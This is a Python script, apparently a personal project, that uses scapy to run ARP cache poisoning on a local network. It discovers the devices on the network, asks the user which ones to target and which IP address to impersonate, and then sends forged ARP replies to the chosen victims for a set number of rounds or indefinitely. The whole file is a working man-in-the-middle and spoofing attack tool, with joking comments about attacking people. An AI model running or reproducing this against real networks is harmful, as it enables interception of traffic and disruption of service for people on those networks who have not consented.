from scapy.all import *
import logging
import time

import discover


def single_target_poison_arp(who_i_pretend_to_be_IP: str, my_MAC: str, victim_MAC: str):
    arp = ARP(op=2, psrc=who_i_pretend_to_be_IP, hwsrc=my_MAC)
    ether = Ether(src=my_MAC, dst=victim_MAC)
    forged_packet = ether / arp

    # the diff between sendp and srp=send recieve packet is that sendp does not wait for
    # response and i should use it in this case since i do not await response. Compared
    # to the discovery in which i actually want to get the info of who is in the network.
    sendp(forged_packet)


def poison_arp(
    victim_MAC: list[str],
    who_i_pretend_to_be_IP: str,
    my_MAC: str,
    num_rounds: int,
    transmission_delay_s: int = 1,
):
    """
    It should be noted that the transmission delaty is per transmission rount (one round
    is on arp op=2 message to every target not between individual targets)
    """
    if num_rounds == -1:
        while True:
            for v_MAC in victim_MAC:
                single_target_poison_arp(who_i_pretend_to_be_IP, my_MAC, v_MAC)
            time.sleep(transmission_delay_s)
    else:
        while num_rounds > 0:
            for v_MAC in victim_MAC:
                single_target_poison_arp(who_i_pretend_to_be_IP, my_MAC, v_MAC)
            num_rounds -= 1
            time.sleep(transmission_delay_s)


# TODO: Use automatically the discovered adresses in a selection menu where the user can
#       choose which prople to attack. It should be parsed somehow with something like
#       comma separated input from the used for example have a menu
#           1: IP1
#           2: IP2
#           3: IP3
#       Who will you attack <slightly-spooky-and-very-evil-face>? > 1, 3


def arp_attack():
    # TODO: Add validation cuz the users are evil ;(

    logger = logging.getLogger(__name__)

    network = input(
        "Which network should be scanned?\n"
        "Provide an IP address with its subnet mask (CIDR notation).\n"
        "The host portion of the IP address will be ignored.\n"
        "Example: 192.168.178.115/24\n"
        "> "
    )

    devices = discover.discover_devices(network)
    for i, device in enumerate(devices):
        print(f"Dev {i}:\n\tIP: {device['IP']}\n\tMAC: {device['MAC']}")

    target_nums_input: str = input(
        "Which which divices to target (comma separated; no spaces;e.g. 0,3,4)?\n> "
    )
    target_nums: list[int] = list(map(int, target_nums_input.split(",")))

    victim_MAC: list[str] = []
    for target_num in target_nums:
        if 0 <= target_num <= len(devices) - 1:
            victim_MAC.append(devices[target_num]["MAC"])

    who_i_pretend_to_be_IP = input("Who do you pretend to be (IP)?\n> ")
    transmission_delay = int(input("Transmission delay between rounds (s)\n> "))
    num_rounds = int(
        input("How many rounds (-1 if you don't want to stop after x rounds):\n> ")
    )

    # Use the MAC of the interface scapy will actually transmit on not the
    # host's hardware MAC (getnode() from sockets returns an int for the wrong interface)
    my_MAC = get_if_hwaddr(conf.iface)

    logger.info(
        f"Starting ARP poisoning with config: victim_MAC={victim_MAC}, who_i_pretend_to_be_IP={who_i_pretend_to_be_IP}, my_MAC={my_MAC}, transmission_delay_s={transmission_delay}, num_rounds={num_rounds}"
    )
    poison_arp(
        victim_MAC,
        who_i_pretend_to_be_IP,
        my_MAC,
        num_rounds,
        transmission_delay,
    )
    logger.info(f"Finished ARP poisoning")
